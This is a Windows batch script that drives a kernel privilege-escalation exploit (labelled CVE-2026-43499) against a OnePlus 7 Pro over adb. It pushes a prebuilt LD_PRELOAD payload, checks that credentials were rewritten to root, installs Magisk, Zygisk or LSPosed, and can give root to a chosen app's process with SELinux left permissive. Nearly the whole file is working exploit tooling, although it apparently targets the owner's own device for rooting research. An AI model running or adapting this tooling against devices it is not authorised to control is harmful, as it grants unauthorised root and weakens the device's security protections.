@echo off
rem Temporary root on OnePlus 7 Pro (GM1910, 4.14.190-perf+ / SM8150)
rem via CVE-2026-43499 (PI-futex proxy-lock rollback) + sigreturn vregs
rem overlay + parked select() fops table, then a cred rewrite.
rem
rem   run-root.bat                    root + Magisk + Zygisk (auto-detect)
rem   run-root.bat -r <package>       launch an app and root its process
rem   run-root.bat -m                 Magisk only (no Zygisk)
rem   run-root.bat -z                 force Zygisk (skip the provider check)
rem   run-root.bat -lsp               force LSPosed recovery (implies -z)
rem   run-root.bat -n                 exploit only (no Magisk)
rem   run-root.bat -s <serial>        choose a device
rem   run-root.bat -k                 keep the pushed payload
rem   run-root.bat -h                 help
rem
rem Root and Magisk modes end with SELinux Enforcing. App mode (-r) is
rem permissive while in use. A reboot clears the session.
setlocal EnableExtensions EnableDelayedExpansion
set "ROOT=%~dp0"
set "DEV_TMP=/data/local/tmp"
set "PAYLOAD_NAME=lspriv-root.so"
set "BIN=%ROOT%research\cve-2026-43499\attempt\exploit\preload.so"
set "MAGISK_BIN=%ROOT%artifacts\magisk\magisk"
set "SERIAL="
set "KEEP=0"
set "ROOT_APP="
set "MAGISK=1"
set "ZYG=1"
set "FORCE_Z=0"
set "FORCE_LSP=0"

:parse
if "%~1"=="" goto ready
if /i "%~1"=="-s" goto arg_serial
if /i "%~1"=="--serial" goto arg_serial
if /i "%~1"=="-r" goto arg_app
if /i "%~1"=="--root-app" goto arg_app
if /i "%~1"=="-m" (set "MAGISK=1" & set "ZYG=0" & shift & goto parse)
if /i "%~1"=="--magisk" (set "MAGISK=1" & set "ZYG=0" & shift & goto parse)
if /i "%~1"=="-z" (set "MAGISK=1" & set "ZYG=1" & set "FORCE_Z=1" & shift & goto parse)
if /i "%~1"=="--zygisk" (set "MAGISK=1" & set "ZYG=1" & set "FORCE_Z=1" & shift & goto parse)
if /i "%~1"=="-lsp" (set "MAGISK=1" & set "ZYG=1" & set "FORCE_Z=1" & set "FORCE_LSP=1" & shift & goto parse)
if /i "%~1"=="--lsposed" (set "MAGISK=1" & set "ZYG=1" & set "FORCE_Z=1" & set "FORCE_LSP=1" & shift & goto parse)
if /i "%~1"=="-n" (set "MAGISK=0" & set "ZYG=0" & shift & goto parse)
if /i "%~1"=="--self" (set "MAGISK=0" & set "ZYG=0" & shift & goto parse)
if /i "%~1"=="-k" (set "KEEP=1" & shift & goto parse)
if /i "%~1"=="--keep" (set "KEEP=1" & shift & goto parse)
if /i "%~1"=="-h" goto usage
if /i "%~1"=="--help" goto usage
echo unknown option: %~1
exit /b 2

:arg_serial
if "%~2"=="" (
    echo -s needs a value
    exit /b 2
)
set "SERIAL=%~2"
shift
shift
goto parse

:arg_app
if "%~2"=="" (
    echo -r needs a package name
    exit /b 2
)
set "ROOT_APP=%~2"
shift
shift
goto parse

:ready
where adb >nul 2>&1
if errorlevel 1 (
    echo FAILED: adb not found in PATH
    exit /b 1
)
if not exist "%BIN%" (
    echo FAILED: payload missing: %BIN%
    echo build it first:
    echo   make -C research\cve-2026-43499\attempt\exploit NDK=%%NDK%%
    exit /b 1
)

if not "%SERIAL%"=="" goto have_serial
set "COUNT=0"
for /f "skip=1 tokens=2" %%d in ('adb devices') do if "%%d"=="device" set /a COUNT+=1
if not "%COUNT%"=="1" (
    echo FAILED: expected exactly one device, found %COUNT% ^(use -s ^<serial^>^)
    exit /b 1
)
set "ADB=adb"
goto after_serial

:have_serial
set "ADB=adb -s %SERIAL%"

:after_serial
call :shell_line BOOT "getprop sys.boot_completed"
if not "%BOOT%"=="1" (
    echo FAILED: device not booted ^(sys.boot_completed=%BOOT%^)
    exit /b 1
)

echo ==^> device
%ADB% shell id
echo ==^> push payload
%ADB% push "%BIN%" "%DEV_TMP%/%PAYLOAD_NAME%" >nul
if errorlevel 1 (
    echo FAILED: push failed
    exit /b 1
)

if not "%ROOT_APP%"=="" goto run_app
if "%MAGISK%"=="1" goto run_magisk

echo ==^> run exploit ^(about a minute; temporary root^)
%ADB% shell "cd %DEV_TMP% && LD_PRELOAD=./%PAYLOAD_NAME% id" > "%TEMP%\lspriv_out.txt" 2>&1
type "%TEMP%\lspriv_out.txt"

findstr /c:"uid=0 euid=0" "%TEMP%\lspriv_out.txt" >nul
if errorlevel 1 (
    echo FAILED: cred rewrite not confirmed
    goto cleanup_fail
)
findstr /c:"uid=0(root)" "%TEMP%\lspriv_out.txt" >nul
if errorlevel 1 (
    echo FAILED: id output is not root
    goto cleanup_fail
)
goto verify

:run_magisk
if not exist "%MAGISK_BIN%" (
    echo FAILED: magisk binary missing: %MAGISK_BIN%
    echo fetch it first: tooling\fetch-magisk.sh v31.1 artifacts\magisk
    exit /b 1
)
set "MAGISK_STAGE=%ROOT%artifacts\magisk\stage"
if not exist "%MAGISK_STAGE%\lib\arm64-v8a" (
    echo FAILED: magisk stage missing: %MAGISK_STAGE%
    echo fetch it first: tooling\fetch-magisk.sh v31.1 artifacts\magisk
    exit /b 1
)
%ADB% push "%MAGISK_BIN%" "%DEV_TMP%/magisk" >nul
if errorlevel 1 (
    echo FAILED: push magisk failed
    exit /b 1
)
%ADB% push "%MAGISK_STAGE%\lib\arm64-v8a" "%DEV_TMP%/magisk-libs" >nul
%ADB% push "%MAGISK_STAGE%\assets" "%DEV_TMP%/magisk-assets" >nul
%ADB% push "%ROOT%scripts\device\magisk-setup.sh" "%DEV_TMP%/magisk-setup.sh" >nul
%ADB% push "%ROOT%scripts\device\magisk-seed.sh" "%DEV_TMP%/magisk-seed.sh" >nul
echo ==^> activate magisk ^(tmpfs + policy + Enforcing; about a minute^)
%ADB% shell "cd %DEV_TMP%; chmod 755 magisk magisk-setup.sh magisk-seed.sh; LSPRIV_PERMISSIVE=1 LD_PRELOAD=./%PAYLOAD_NAME% sh ./magisk-setup.sh"
if "%ZYG%"=="1" (
    %ADB% push "%ROOT%scripts\device\magisk-zygisk.sh" "%DEV_TMP%/magisk-zygisk.sh" >nul
    echo ==^> activate zygisk ^(generic: sepolicy + boot stages + zygote restart^)
    %ADB% shell "/debug_ramdisk/magisk su -c \"FORCE_Z=%FORCE_Z% FORCE_LSP=%FORCE_LSP% sh %DEV_TMP%/magisk-zygisk.sh\""
)
echo ==^> verify
%ADB% shell "/debug_ramdisk/magisk -v"
%ADB% shell "/debug_ramdisk/magisk su -c \"id -u\""
%ADB% shell "ps -A -o PID,USER,NAME 2>/dev/null | grep magiskd"
%ADB% shell getenforce | findstr /c:"Enforcing" >nul
if errorlevel 1 (
    echo FAILED: SELinux is not Enforcing
    exit /b 1
)
echo OK: magisk installed for this session; su: /debug_ramdisk/magisk su -c "id"
exit /b 0

:run_app
echo ==^> launch %ROOT_APP%
%ADB% shell pm enable %ROOT_APP% >nul 2>&1
set "COMP="
for /f "delims=" %%a in ('%ADB% shell cmd package resolve-activity --brief -a android.intent.action.MAIN -c android.intent.category.LAUNCHER -p %ROOT_APP% 2^>nul') do set "COMP=%%a"
if "%COMP%"=="" (
    echo FAILED: no launcher activity for %ROOT_APP%
    goto cleanup_fail
)
%ADB% shell am start -n %COMP% >nul 2>&1
ping -n 4 127.0.0.1 >nul
set "TPID="
call :shell_line TPID "pidof %ROOT_APP%"
if "%TPID%"=="" (
    echo FAILED: %ROOT_APP% is not running
    goto cleanup_fail
)
echo   pid=%TPID%

echo ==^> root that process ^(permissive while testing^)
%ADB% shell "cd %DEV_TMP% && LSPRIV_TARGET_PID=%TPID% LSPRIV_PERMISSIVE=1 LD_PRELOAD=./%PAYLOAD_NAME% id" > "%TEMP%\lspriv_out.txt" 2>&1
type "%TEMP%\lspriv_out.txt"
findstr /c:"ok=1" "%TEMP%\lspriv_out.txt" >nul
if errorlevel 1 (
    echo FAILED: target cred rewrite not confirmed
    goto cleanup_fail
)
%ADB% shell ps -o PID,USER,NAME -p %TPID% > "%TEMP%\lspriv_ps.txt" 2>&1
type "%TEMP%\lspriv_ps.txt"
findstr /r /c:" root " "%TEMP%\lspriv_ps.txt" >nul
if errorlevel 1 (
    echo FAILED: target process is not root
    del "%TEMP%\lspriv_ps.txt" >nul 2>&1
    goto cleanup_fail
)
del "%TEMP%\lspriv_ps.txt" >nul 2>&1
echo OK: %ROOT_APP% pid %TPID% runs as uid 0; SELinux permissive until reboot
goto cleanup

:verify
echo ==^> verify
set "ENF="
call :shell_line ENF "getenforce"
if "%ENF%"=="" (
    ping -n 2 127.0.0.1 >nul
    call :shell_line ENF "getenforce"
)
if "%ENF%"=="" set "ENF=unknown"
echo   selinux: %ENF%

:cleanup
echo ==^> cleanup
if "%KEEP%"=="0" %ADB% shell "rm -f %DEV_TMP%/%PAYLOAD_NAME% %DEV_TMP%/log_*.txt" >nul 2>&1
del "%TEMP%\lspriv_out.txt" >nul 2>&1
exit /b 0

:cleanup_fail
if "%KEEP%"=="0" %ADB% shell "rm -f %DEV_TMP%/%PAYLOAD_NAME% %DEV_TMP%/log_*.txt" >nul 2>&1
del "%TEMP%\lspriv_out.txt" >nul 2>&1
exit /b 1

:shell_line
rem %1 = variable name, %2 = command; reads the first output line into %1
set "%~1="
%ADB% shell %~2 > "%TEMP%\lspriv_line.txt" 2>nul
if exist "%TEMP%\lspriv_line.txt" set /p "%~1="<"%TEMP%\lspriv_line.txt"
del "%TEMP%\lspriv_line.txt" >nul 2>&1
exit /b 0

:usage
echo Usage: run-root.bat [options]
echo.
echo   -r, --root-app ^<pkg^>  launch the app and root its process (permissive)
echo   -m, --magisk          Magisk only (session root, ends with Enforcing)
echo   -z, --zygisk          force Zygisk (skip the provider check)
echo   -lsp, --lsposed       force LSPosed recovery (implies -z)
echo   -n, --self            exploit only (no Magisk)
echo   -s, --serial ^<SN^>     adb serial (needed when several devices are attached)
echo   -k, --keep            keep the pushed payload on the device
echo   -h, --help            this help
echo.
echo No options: root + Magisk + Zygisk (auto-detect).
echo Root and Magisk modes end with Enforcing; app mode is permissive.
echo A reboot clears everything.
exit /b 0
